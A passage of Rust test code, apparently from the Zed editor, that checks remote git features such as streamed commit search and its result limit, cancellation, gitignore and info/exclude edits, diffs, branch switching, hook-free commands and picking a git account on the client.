    .await;

    let commit_data = (0..COMMIT_COUNT)
        .map(|index| {
            let sha = Oid::from_str(&format!("{:040x}", index + 1)).unwrap();
            (
                CommitData {
                    sha,
                    parents: Default::default(),
                    author_name: SharedString::from("Author"),
                    author_email: SharedString::from("author@example.com"),
                    commit_timestamp: index as i64,
                    subject: SharedString::from(format!("Subject {index}")),
                    message: SharedString::from(format!("needle commit {index}")),
                },
                false,
            )
        })
        .collect::<Vec<_>>();
    let expected_shas = commit_data
        .iter()
        .map(|(commit_data, _)| commit_data.sha.to_string())
        .collect::<HashSet<_>>();
    fs.set_commit_data(Path::new(path!("/code/project1/.git")), commit_data);

    let (project, _headless) = init_test(&fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .expect("should open remote worktree");
    server_cx.run_until_parked();
    cx.run_until_parked();
    project
        .update(cx, |project, cx| project.git_scans_complete(cx))
        .await;

    let (remote_client, repository_id) = project.read_with(cx, |project, cx| {
        let repository = project
            .active_repository(cx)
            .expect("remote project should have an active repository");
        let repository_id = repository.read(cx).snapshot().id;
        let remote_client = project
            .remote_client()
            .expect("project should have a remote client");
        (remote_client, repository_id)
    });
    let proto_client = remote_client.read_with(cx, |remote_client, _| remote_client.proto_client());
    let mut stream = proto_client
        .request_stream(proto::SearchCommits {
            project_id: proto::REMOTE_SERVER_PROJECT_ID,
            repository_id: repository_id.to_proto(),
            log_source: Some(proto::GitLogSource {
                source: Some(proto::git_log_source::Source::All(
                    proto::GitLogSourceAll {},
                )),
            }),
            query: "needle".to_string(),
            case_sensitive: true,
            ..Default::default()
        })
        .await
        .expect("search commits stream should start");

    let mut chunks = Vec::new();
    let mut filters_versions = Vec::new();
    while let Some(response) = futures::StreamExt::next(&mut stream).await {
        let response = response.expect("search commits chunk should succeed");
        filters_versions.push(response.filters_version);
        chunks.push(response.shas);
    }
    assert!(
        filters_versions.first().is_some_and(Option::is_some),
        "the first answer says the server applies every filter"
    );
    let chunks = chunks
        .into_iter()
        .filter(|chunk| !chunk.is_empty())
        .collect::<Vec<_>>();

    assert!(
        chunks.len() > 1,
        "expected search results to stream in multiple chunks"
    );
    for chunk in chunks.iter().take(chunks.len() - 1) {
        assert!(
            chunk.len() <= RESPONSE_MAX_SIZE,
            "non-final chunks should meet the target byte size"
        );
    }

    let actual_shas = chunks.into_iter().flatten().collect::<HashSet<_>>();
    assert_eq!(actual_shas, expected_shas);
}

#[gpui::test]
async fn test_remote_search_commits_applies_the_filters_after_author(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                ".git": {},
                "file.txt": "content",
            },
        }),
    )
    .await;

    let sha = |byte: u8| Oid::from_bytes(&[byte; 20]).unwrap();
    let commit = |byte: u8, author: &str, timestamp: i64, parents: usize| {
        (
            CommitData {
                sha: sha(byte),
                parents: (0..parents).map(|parent| sha(100 + parent as u8)).collect(),
                author_name: SharedString::from(author.to_string()),
                author_email: SharedString::from("someone@example.com"),
                commit_timestamp: timestamp,
                subject: SharedString::from("subject"),
                message: SharedString::from("needle"),
            },
            false,
        )
    };
    fs.set_commit_data(
        Path::new(path!("/code/project1/.git")),
        [
            commit(1, "山田 太郎", 100, 1),
            commit(2, "山田 花子", 200, 1),
            commit(3, "山田 太郎", 300, 2),
            commit(4, "鈴木 太郎", 400, 1),
        ],
    );

    let (project, _headless) = init_test(&fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .expect("should open remote worktree");
    server_cx.run_until_parked();
    cx.run_until_parked();
    project
        .update(cx, |project, cx| project.git_scans_complete(cx))
        .await;
    let repository = project.read_with(cx, |project, cx| {
        project
            .active_repository(cx)
            .expect("remote project should have an active repository")
    });

    let search = |args: git::repository::SearchCommitArgs, cx: &mut TestAppContext| {
        let (request_tx, request_rx) = smol::channel::unbounded();
        let task = repository.update(cx, |repository, cx| {
            repository.search_commits(git::repository::LogSource::All, args, request_tx, cx)
        });
        async move {
            let result = task.await;
            let mut found = Vec::new();
            while let Ok(oid) = request_rx.try_recv() {
                found.push(oid);
            }
            found.sort_by_key(|oid| oid.to_string());
            (result, found)
        }
    };

    // Two authors, a period and no merges: all filters an older server would have dropped.
    let task = search(
        git::repository::SearchCommitArgs {
            query: "needle".into(),
            authors: vec!["山田".into(), "太郎".into()],
            since: Some(50),
            until: Some(350),
            merges: git::commit_search::MergeFilter::Exclude,
            ..Default::default()
        },
        cx,
    );
    server_cx.run_until_parked();
    cx.run_until_parked();
    let (result, found) = task.await;
    result.expect("the search should succeed");
    assert_eq!(found, [sha(1)]);

    let task = search(
        git::repository::SearchCommitArgs {
            commits: Some(vec![sha(2), sha(4)]),
            ..Default::default()
        },
        cx,
    );
    server_cx.run_until_parked();
    cx.run_until_parked();
    let (result, found) = task.await;
    result.expect("the search should succeed");
    assert_eq!(found, [sha(2), sha(4)]);

    // The server's reason for refusing a search reaches the client.
    let task = search(
        git::repository::SearchCommitArgs {
            path: Some("src".into()),
            ..Default::default()
        },
        cx,
    );
    server_cx.run_until_parked();
    cx.run_until_parked();
    let (result, found) = task.await;
    assert!(result.is_err());
    assert!(found.is_empty());
}

#[gpui::test]
async fn test_remote_search_commits_stops_at_the_result_limit(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let limit = git::commit_search::COMMIT_SEARCH_RESULT_LIMIT;
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                ".git": {},
                "file.txt": "content",
            },
        }),
    )
    .await;
    fs.set_commit_data(
        Path::new(path!("/code/project1/.git")),
        (0..limit + 50).map(|index| {
            (
                CommitData {
                    sha: Oid::from_str(&format!("{:040x}", index + 1)).unwrap(),
                    parents: Default::default(),
                    author_name: SharedString::from("Author"),
                    author_email: SharedString::from("author@example.com"),
                    commit_timestamp: index as i64,
                    subject: SharedString::from("subject"),
                    message: SharedString::from("needle"),
                },
                false,
            )
        }),
    );

    let (project, _headless) = init_test(&fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .expect("should open remote worktree");
    server_cx.run_until_parked();
    cx.run_until_parked();
    project
        .update(cx, |project, cx| project.git_scans_complete(cx))
        .await;
    let repository = project.read_with(cx, |project, cx| {
        project
            .active_repository(cx)
            .expect("remote project should have an active repository")
    });

    let (request_tx, request_rx) = smol::channel::unbounded();
    let task = repository.update(cx, |repository, cx| {
        repository.search_commits(
            git::repository::LogSource::All,
            git::repository::SearchCommitArgs {
                query: "needle".into(),
                ..Default::default()
            },
            request_tx,
            cx,
        )
    });
    server_cx.run_until_parked();
    cx.run_until_parked();
    task.await.expect("the search should succeed");
    let mut found_count = 0;
    while request_rx.try_recv().is_ok() {
        found_count += 1;
    }
    // The client cannot tell the server to stop, so the server stops at the limit itself rather
    // than sending the whole history over for the client to throw away.
    assert_eq!(found_count, limit);
}

#[gpui::test]
async fn test_remote_search_commits_stops_the_servers_search_when_dropped(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                ".git": {},
                "file.txt": "content",
            },
        }),
    )
    .await;
    let dot_git = Path::new(path!("/code/project1/.git"));
    // One chunk's worth, which the server sends on while its search goes on.
    fs.set_commit_data(
        dot_git,
        (0..100).map(|index| {
            (
                CommitData {
                    sha: Oid::from_str(&format!("{:040x}", index + 1)).unwrap(),
                    parents: Default::default(),
                    author_name: SharedString::from("Author"),
                    author_email: SharedString::from("author@example.com"),
                    commit_timestamp: index as i64,
                    subject: SharedString::from("subject"),
                    message: SharedString::from("needle"),
                },
                false,
            )
        }),
    );
    let hold = Arc::new(());
    fs.set_commit_search_hold(dot_git, Some(hold.clone()));
    let running_searches = |hold: &Arc<()>| Arc::strong_count(hold) - 2;

    let (project, _headless) = init_test(&fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .expect("should open remote worktree");
    server_cx.run_until_parked();
    cx.run_until_parked();
    project
        .update(cx, |project, cx| project.git_scans_complete(cx))
        .await;
    let repository = project.read_with(cx, |project, cx| {
        project
            .active_repository(cx)
            .expect("remote project should have an active repository")
    });

    let (request_tx, request_rx) = smol::channel::unbounded();
    let task = repository.update(cx, |repository, cx| {
        repository.search_commits(
            git::repository::LogSource::All,
            git::repository::SearchCommitArgs {
                query: "needle".into(),
                ..Default::default()
            },
            request_tx,
            cx,
        )
    });
    server_cx.run_until_parked();
    cx.run_until_parked();
    server_cx.run_until_parked();
    assert!(request_rx.try_recv().is_ok(), "the first chunk arrives");
    assert_eq!(running_searches(&hold), 1, "the server is still searching");

    // What the 中止 button and a new search do: drop the running search.
    drop(task);
    cx.run_until_parked();
    server_cx.run_until_parked();
    assert_eq!(
        running_searches(&hold),
        0,
        "dropping the search on the client stops the server's search"
    );
}

#[gpui::test]
async fn test_remote_archive_git_operations_are_supported(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        "/project",
        json!({
            ".git": {},
            "file.txt": "content",
        }),
    )
    .await;
    fs.set_branch_name(Path::new("/project/.git"), Some("main"));
    fs.set_head_for_repo(
        Path::new("/project/.git"),
        &[("file.txt", "content".into())],
        "head-sha",
    );

    let (project, _headless) = init_test(&fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(Path::new("/project"), true, cx)
        })
        .await
        .expect("should open remote worktree");
    cx.run_until_parked();

    let repository = project.read_with(cx, |project, cx| {
        project
            .active_repository(cx)
            .expect("remote project should have an active repository")
    });

    let head_sha = cx
        .update(|cx| repository.update(cx, |repository, _| repository.head_sha()))
        .await
        .expect("head_sha request should complete")
        .expect("head_sha should succeed")
        .expect("HEAD should exist");

    cx.run_until_parked();

    cx.update(|cx| {
        repository.update(cx, |repository, _| {
            repository.update_ref("refs/zed-tests/archive-checkpoint".to_string(), head_sha)
        })
    })
    .await
    .expect("update_ref request should complete")
    .expect("update_ref should succeed for remote repository");

    cx.run_until_parked();

    cx.update(|cx| {
        repository.update(cx, |repository, _| {
            repository.delete_ref("refs/zed-tests/archive-checkpoint".to_string())
        })
    })
    .await
    .expect("delete_ref request should complete")
    .expect("delete_ref should succeed for remote repository");

    cx.run_until_parked();

    cx.update(|cx| repository.update(cx, |repository, _| repository.repair_worktrees()))
        .await
        .expect("repair_worktrees request should complete")
        .expect("repair_worktrees should succeed for remote repository");

    cx.run_until_parked();

    let (staged_commit_sha, unstaged_commit_sha) = cx
        .update(|cx| repository.update(cx, |repository, _| repository.create_archive_checkpoint()))
        .await
        .expect("create_archive_checkpoint request should complete")
        .expect("create_archive_checkpoint should succeed for remote repository");

    cx.run_until_parked();

    cx.update(|cx| {
        repository.update(cx, |repository, _| {
            repository.restore_archive_checkpoint(staged_commit_sha, unstaged_commit_sha)
        })
    })
    .await
    .expect("restore_archive_checkpoint request should complete")
    .expect("restore_archive_checkpoint should succeed for remote repository");
}

#[gpui::test]
async fn test_add_path_to_gitignore_in_remote_repository(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        "/project",
        json!({
            ".git": {},
            ".gitignore": "existing\n",
            "logs": {
                "app.log": ""
            },
            "tmp.txt": "",
        }),
    )
    .await;
    fs.set_branch_name(Path::new("/project/.git"), Some("main"));
    fs.set_head_for_repo(
        Path::new("/project/.git"),
        &[(".gitignore", "existing\n".into())],
        "head-sha",
    );

    let (project, _headless) = init_test(&fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(Path::new("/project"), true, cx)
        })
        .await
        .expect("should open remote worktree");
    cx.run_until_parked();

    let repository = project.read_with(cx, |project, cx| {
        project
            .active_repository(cx)
            .expect("remote project should have an active repository")
    });

    for (path, is_dir) in [("tmp.txt", false), ("logs", true), ("tmp.txt", false)] {
        let repo_path = RepoPath::new(path).expect("path should be a valid repo path");
        cx.update(|cx| {
            repository.update(cx, |repository, _| {
                repository.add_path_to_gitignore(&repo_path, is_dir)
            })
        })
        .await
        .expect("add to .gitignore request should complete")
        .expect("add to .gitignore should succeed for remote repository");
    }

    server_cx.run_until_parked();
    cx.run_until_parked();

    assert_eq!(
        fs.load(Path::new("/project/.gitignore"))
            .await
            .expect(".gitignore should be readable"),
        "existing\ntmp.txt\nlogs/\n"
    );
}

#[gpui::test]
async fn test_add_path_to_git_info_exclude_in_remote_repository(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        "/project",
        json!({
            ".git": {},
            "logs": {
                "app.log": ""
            },
            "tmp.txt": "",
        }),
    )
    .await;
    fs.set_branch_name(Path::new("/project/.git"), Some("main"));
    fs.set_head_for_repo(Path::new("/project/.git"), &[], "head-sha");

    let (project, _headless) = init_test(&fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(Path::new("/project"), true, cx)
        })
        .await
        .expect("should open remote worktree");
    cx.run_until_parked();

    let repository = project.read_with(cx, |project, cx| {
        project
            .active_repository(cx)
            .expect("remote project should have an active repository")
    });

    for (path, is_dir) in [("tmp.txt", false), ("logs", true), ("tmp.txt", false)] {
        let repo_path = RepoPath::new(path).expect("path should be a valid repo path");
        cx.update(|cx| {
            repository.update(cx, |repository, _| {
                repository.add_path_to_git_info_exclude(&repo_path, is_dir)
            })
        })
        .await
        .expect("add to info/exclude request should complete")
        .expect("add to info/exclude should succeed for remote repository");
    }

    server_cx.run_until_parked();
    cx.run_until_parked();

    assert_eq!(
        fs.load(Path::new("/project/.git/info/exclude"))
            .await
            .expect("info/exclude should be readable"),
        "tmp.txt\nlogs/\n"
    );
}

#[gpui::test]
async fn test_add_path_to_git_info_exclude_in_remote_linked_worktree(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        "/project",
        json!({
            ".git": {
                "HEAD": "ref: refs/heads/main",
                "config": "[core]\n\tbare = false\n",
                "info": {
                    "exclude": "existing\n",
                },
                "worktrees": {
                    "linked": {
                        "HEAD": "ref: refs/heads/linked",
                        "commondir": "../..",
                        "gitdir": "/worktree/.git",
                    },
                },
            },
        }),
    )
    .await;
    fs.insert_tree(
        "/worktree",
        json!({
            ".git": "gitdir: ../project/.git/worktrees/linked\n",
            "logs": {
                "app.log": "",
            },
            "tmp.txt": "",
        }),
    )
    .await;
    let repository_dir = Path::new("/project/.git/worktrees/linked");
    fs.set_branch_name(repository_dir, Some("linked"));
    fs.set_head_for_repo(repository_dir, &[], "head-sha");

    let (project, _headless) = init_test(&fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(Path::new("/worktree"), true, cx)
        })
        .await
        .expect("should open remote linked worktree");
    cx.run_until_parked();

    let repository = project.read_with(cx, |project, cx| {
        project
            .active_repository(cx)
            .expect("remote linked worktree should have an active repository")
    });

    for (path, is_dir) in [("tmp.txt", false), ("logs", true), ("tmp.txt", false)] {
        let repo_path = RepoPath::new(path).expect("path should be a valid repo path");
        cx.update(|cx| {
            repository.update(cx, |repository, _| {
                repository.add_path_to_git_info_exclude(&repo_path, is_dir)
            })
        })
        .await
        .expect("add to info/exclude request should complete")
        .expect("add to info/exclude should succeed for remote linked worktree");
    }

    server_cx.run_until_parked();
    cx.run_until_parked();

    assert_eq!(
        fs.load(Path::new("/project/.git/info/exclude"))
            .await
            .expect("shared info/exclude should be readable"),
        "existing\ntmp.txt\nlogs/\n"
    );
    assert!(
        fs.metadata(&repository_dir.join("info/exclude"))
            .await
            .expect("worktree-specific info/exclude metadata should be readable")
            .is_none(),
        "the action should not create a worktree-specific info/exclude"
    );
}

#[gpui::test]
async fn test_remote_git_diffs(cx: &mut TestAppContext, server_cx: &mut TestAppContext) {
    let text_2 = "
        fn one() -> usize {
            1
        }
    "
    .unindent();
    let text_1 = "
        fn one() -> usize {
            0
        }
    "
    .unindent();

    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        "/code",
        json!({
            "project1": {
                ".git": {},
                "src": {
                    "lib.rs": text_2
                },
                "README.md": "# project 1",
            },
        }),
    )
    .await;
    fs.set_index_for_repo(
        Path::new("/code/project1/.git"),
        &[("src/lib.rs", text_1.clone())],
    );
    fs.set_head_for_repo(
        Path::new("/code/project1/.git"),
        &[("src/lib.rs", text_1.clone())],
        "deadbeef",
    );

    let (project, _headless) = init_test(&fs, cx, server_cx).await;
    let (worktree, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree("/code/project1", true, cx)
        })
        .await
        .unwrap();
    let worktree_id = cx.update(|cx| worktree.read(cx).id());
    cx.executor().run_until_parked();

    let buffer = project
        .update(cx, |project, cx| {
            project.open_buffer((worktree_id, rel_path("src/lib.rs")), cx)
        })
        .await
        .unwrap();
    let diff = project
        .update(cx, |project, cx| {
            project.open_uncommitted_diff(buffer.clone(), cx)
        })
        .await
        .unwrap();

    diff.read_with(cx, |diff, cx| {
        assert_eq!(diff.base_text_string(cx).unwrap(), text_1);
        assert_eq!(
            diff.secondary_diff()
                .unwrap()
                .read(cx)
                .base_text_string(cx)
                .unwrap(),
            text_1
        );
    });

    // stage the current buffer's contents
    fs.set_index_for_repo(
        Path::new("/code/project1/.git"),
        &[("src/lib.rs", text_2.clone())],
    );

    cx.executor().run_until_parked();
    diff.read_with(cx, |diff, cx| {
        assert_eq!(diff.base_text_string(cx).unwrap(), text_1);
        assert_eq!(
            diff.secondary_diff()
                .unwrap()
                .read(cx)
                .base_text_string(cx)
                .unwrap(),
            text_2
        );
    });

    // commit the current buffer's contents
    fs.set_head_for_repo(
        Path::new("/code/project1/.git"),
        &[("src/lib.rs", text_2.clone())],
        "deadbeef",
    );

    cx.executor().run_until_parked();
    diff.read_with(cx, |diff, cx| {
        assert_eq!(diff.base_text_string(cx).unwrap(), text_2);
        assert_eq!(
            diff.secondary_diff()
                .unwrap()
                .read(cx)
                .base_text_string(cx)
                .unwrap(),
            text_2
        );
    });
}

#[gpui::test]
async fn test_remote_git_diffs_when_recv_update_repository_delay(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    cx.update(|cx| {
        let settings_store = SettingsStore::test(cx);
        cx.set_global(settings_store);
        theme_settings::init(theme::LoadThemes::JustBase, cx);
        release_channel::init(semver::Version::new(0, 0, 0), cx);
        editor::init(cx);
    });

    use editor::Editor;
    use gpui::VisualContext;
    let text_2 = "
        fn one() -> usize {
            1
        }
    "
    .unindent();
    let text_1 = "
        fn one() -> usize {
            0
        }
    "
    .unindent();

    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                "src": {
                    "lib.rs": text_2
                },
                "README.md": "# project 1",
            },
        }),
    )
    .await;

    let (project, _headless) = init_test(&fs, cx, server_cx).await;
    let (worktree, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap();
    let worktree_id = cx.update(|cx| worktree.read(cx).id());
    let buffer = project
        .update(cx, |project, cx| {
            project.open_buffer((worktree_id, rel_path("src/lib.rs")), cx)
        })
        .await
        .unwrap();
    let buffer_id = cx.update(|cx| buffer.read(cx).remote_id());

    let cx = cx.add_empty_window();
    let editor = cx.new_window_entity(|window, cx| {
        Editor::for_buffer(buffer, Some(project.clone()), window, cx)
    });

    // Remote server will send proto::UpdateRepository after the instance of Editor create.
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                ".git": {},
            },
        }),
    )
    .await;

    fs.set_index_for_repo(
        Path::new(path!("/code/project1/.git")),
        &[("src/lib.rs", text_1.clone())],
    );
    fs.set_head_for_repo(
        Path::new(path!("/code/project1/.git")),
        &[("src/lib.rs", text_1.clone())],
        "sha",
    );

    cx.executor().run_until_parked();
    let diff = editor
        .read_with(cx, |editor, cx| {
            editor
                .buffer()
                .read_with(cx, |buffer, _| buffer.diff_for(buffer_id))
        })
        .unwrap();

    diff.read_with(cx, |diff, cx| {
        assert_eq!(diff.base_text_string(cx).unwrap(), text_1);
        assert_eq!(
            diff.secondary_diff()
                .unwrap()
                .read(cx)
                .base_text_string(cx)
                .unwrap(),
            text_1
        );
    });

    // stage the current buffer's contents
    fs.set_index_for_repo(
        Path::new(path!("/code/project1/.git")),
        &[("src/lib.rs", text_2.clone())],
    );

    cx.executor().run_until_parked();
    diff.read_with(cx, |diff, cx| {
        assert_eq!(diff.base_text_string(cx).unwrap(), text_1);
        assert_eq!(
            diff.secondary_diff()
                .unwrap()
                .read(cx)
                .base_text_string(cx)
                .unwrap(),
            text_2
        );
    });

    // commit the current buffer's contents
    fs.set_head_for_repo(
        Path::new(path!("/code/project1/.git")),
        &[("src/lib.rs", text_2.clone())],
        "sha",
    );

    cx.executor().run_until_parked();
    diff.read_with(cx, |diff, cx| {
        assert_eq!(diff.base_text_string(cx).unwrap(), text_2);
        assert_eq!(
            diff.secondary_diff()
                .unwrap()
                .read(cx)
                .base_text_string(cx)
                .unwrap(),
            text_2
        );
    });
}

#[gpui::test]
async fn test_remote_git_branches(cx: &mut TestAppContext, server_cx: &mut TestAppContext) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                ".git": {},
                "README.md": "# project 1",
            },
        }),
    )
    .await;

    let (project, headless_project) = init_test(&fs, cx, server_cx).await;
    let branches = ["main", "dev", "feature-1"];
    let branches_set = branches
        .iter()
        .map(ToString::to_string)
        .collect::<HashSet<_>>();
    fs.insert_branches(Path::new(path!("/code/project1/.git")), &branches);

    let (_worktree, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap();
    // Give the worktree a bit of time to index the file system
    cx.run_until_parked();

    let repository = project.update(cx, |project, cx| project.active_repository(cx).unwrap());

    let remote_branches = repository
        .update(cx, |repository, _| repository.branches())
        .await
        .unwrap()
        .unwrap()
        .branches;

    let new_branch = branches[2];

    let remote_branches = remote_branches
        .into_iter()
        .map(|branch| branch.name().to_string())
        .collect::<HashSet<_>>();

    assert_eq!(&remote_branches, &branches_set);

    cx.update(|cx| {
        repository.update(cx, |repository, _cx| {
            repository.change_branch(new_branch.to_string())
        })
    })
    .await
    .unwrap()
    .unwrap();

    cx.run_until_parked();

    let server_branch = server_cx.update(|cx| {
        headless_project.update(cx, |headless_project, cx| {
            headless_project.git_store.update(cx, |git_store, cx| {
                git_store
                    .repositories()
                    .values()
                    .next()
                    .unwrap()
                    .read(cx)
                    .branch
                    .as_ref()
                    .unwrap()
                    .clone()
            })
        })
    });

    assert_eq!(server_branch.name(), branches[2]);

    // Also try creating a new branch
    cx.update(|cx| {
        repository.update(cx, |repo, _cx| {
            repo.create_branch("totally-new-branch".to_string(), None)
        })
    })
    .await
    .unwrap()
    .unwrap();

    cx.update(|cx| {
        repository.update(cx, |repo, _cx| {
            repo.change_branch("totally-new-branch".to_string())
        })
    })
    .await
    .unwrap()
    .unwrap();

    cx.run_until_parked();

    let server_branch = server_cx.update(|cx| {
        headless_project.update(cx, |headless_project, cx| {
            headless_project.git_store.update(cx, |git_store, cx| {
                git_store
                    .repositories()
                    .values()
                    .next()
                    .unwrap()
                    .read(cx)
                    .branch
                    .as_ref()
                    .unwrap()
                    .clone()
            })
        })
    });

    assert_eq!(server_branch.name(), "totally-new-branch");

    let default_branch = cx
        .update(|cx| repository.update(cx, |repository, _cx| repository.default_branch(false)))
        .await
        .unwrap()
        .unwrap();
    assert_eq!(default_branch.as_deref(), Some("main"));

    let default_branch_with_remote = cx
        .update(|cx| repository.update(cx, |repository, _cx| repository.default_branch(true)))
        .await
        .unwrap()
        .unwrap();
    assert_eq!(default_branch_with_remote.as_deref(), Some("origin/main"));
    assert_eq!(
        cx.read(|cx| repository.read(cx).remote_default_branch.clone())
            .as_deref(),
        Some("origin/main")
    );
}

/// ADR-F90: an agent's command reaches the remote host's hook-free entry point, and the host
/// says so; the git panel's commands keep theirs.
#[gpui::test]
async fn test_remote_git_command_without_hooks(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                ".git": {},
                "README.md": "# project 1",
            },
        }),
    )
    .await;
    let dot_git = Path::new(path!("/code/project1/.git"));
    fs.with_git_state(dot_git, false, |state| {
        state.command_outputs.insert(
            "log -1".to_string(),
            git::repository::GitCommandOutput {
                stdout: "commit\n".to_string(),
                stderr: String::new(),
                exit_code: Some(0),
            },
        );
    })
    .unwrap();

    let (project, _headless_project) = init_test(&fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap();
    cx.run_until_parked();
    let repository = project.update(cx, |project, cx| project.active_repository(cx).unwrap());
    let log = || vec!["log".to_string(), "-1".to_string()];

    let output = repository
        .update(cx, |repository, _| {
            repository.run_git_command_without_hooks(log(), None, HashMap::default())
        })
        .await
        .unwrap()
        .unwrap();
    assert_eq!(output.stdout, "commit\n");
    let output = repository
        .update(cx, |repository, _| repository.run_git_command(log(), None))
        .await
        .unwrap()
        .unwrap();
    assert_eq!(output.stdout, "commit\n");

    // The repository's own scans run commands too.
    let runs = fs
        .with_git_state(dot_git, false, |state| {
            state
                .run_command_log
                .iter()
                .zip(&state.run_command_without_hooks)
                .zip(&state.run_command_envs)
                .filter(|(((args, _), _), _)| *args == log())
                .map(|(((_, _), without_hooks), env)| (*without_hooks, env.clone()))
                .collect::<Vec<_>>()
        })
        .unwrap();
    assert_eq!(
        runs,
        vec![(true, HashMap::default()), (false, HashMap::default())],
        "the request's key does not reach git as a variable"
    );
}

/// ADR-F93: the account picked on the client, under the host's connection and the
/// repository's path there, is who commits on the host are made as. The host is told only the
/// account's public part. A host that does not take it (a server from before git accounts) makes
/// the picker say so, and commits are refused rather than made as someone else.
#[gpui::test]
async fn test_remote_git_account_is_picked_on_the_client(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    use project::git_accounts::{IgnoreGitAccountIdentityForTests, RemoteGitAccountStatus};
    use settings::GitAccountContent;

    #[allow(clippy::disallowed_methods)]
    #[track_caller]
    fn git(work_dir: &Path, args: &[&str]) -> String {
        let output = std::process::Command::new("git")
            .current_dir(work_dir)
            .args(args)
            .output()
            .expect("git should run");
        assert!(
            output.status.success(),
            "git {args:?} failed: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        String::from_utf8_lossy(&output.stdout)
            .trim_end()
            .to_string()
    }

    cx.executor().allow_parking();
    server_cx.executor().allow_parking();
    let temp_dir = tempfile::tempdir().expect("a directory for the test");
    let work_dir = temp_dir.path().join("project");
    std::fs::create_dir_all(&work_dir).expect("the project directory");
    git(&work_dir, &["init"]);
    for (key, value) in [
        ("user.name", "Host User"),
        ("user.email", "host@example.com"),
        ("commit.gpgsign", "false"),
    ] {
        git(&work_dir, &["config", key, value]);
    }

    let server_fs: Arc<dyn Fs> = fs::RealFs::new(None, server_cx.executor());
    let (project, headless_project) = init_test_with_fs(server_fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(&work_dir, true, cx)
        })
        .await
        .unwrap();
    let settle = |cx: &mut TestAppContext, server_cx: &mut TestAppContext| {
        for _ in 0..3 {
            server_cx.run_until_parked();
            cx.run_until_parked();
        }
    };
    // The host scans a real directory, on threads of its own.
    let mut repository = None;
    for _ in 0..200 {
        settle(cx, server_cx);
        repository = project.update(cx, |project, cx| project.active_repository(cx));
        if repository.is_some() {
            break;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    let repository = repository.expect("the client gets the host's repository");
    settle(cx, server_cx);
    let key = project.read_with(cx, |project, cx| {
        project
            .git_store()
            .read(cx)
            .git_account_key(repository.read(cx))
            .expect("git accounts apply to a remote server's repositories")
    });
    assert!(key.starts_with("mock:"), "{key}");
    assert!(key.ends_with(&*work_dir.to_string_lossy()), "{key}");
    let status = |cx: &mut TestAppContext| {
        repository.read_with(cx, |repository, _| {
            repository.remote_git_account_status().cloned()
        })
    };
    assert_eq!(status(cx), Some(RemoteGitAccountStatus::Applied));

    let pick = |email: &str, picked: bool, cx: &mut TestAppContext| {
        let key = key.clone();
        let email = email.to_string();
        cx.update(|cx| {
            SettingsStore::update_global(cx, |store, cx| {
                store.update_user_settings(cx, |settings| {
                    let git = settings.git.get_or_insert_default();
                    git.accounts = Some(vec![GitAccountContent {
                        id: "work".to_string(),
                        name: "Ada Work".to_string(),
                        email,
                        host: Some("github.com".to_string()),
                        login: Some("ada-work".to_string()),
                        signing_key: None,
                        ssh_key: Some(path!("/home/ada/.ssh/id_work").to_string()),
                    }]);
                    let project_accounts = git.project_accounts.get_or_insert_default();
                    if picked {
                        project_accounts.insert(key, "work".to_string());
                    } else {
                        project_accounts.remove(&key);
                    }
                })
            })
        });
    };
    let commit = |message: &str, cx: &mut TestAppContext| {
        let askpass = askpass::AskPassDelegate::new(&mut cx.to_async(), |_, _, _| {});
        repository.update(cx, |repository, cx| {
            repository.commit(
                message.to_string().into(),
                None,
                git::repository::CommitOptions {
                    allow_empty: true,
                    ..Default::default()
                },
                askpass,
                cx,
            )
        })
    };
    let host_identity = |server_cx: &mut TestAppContext| {
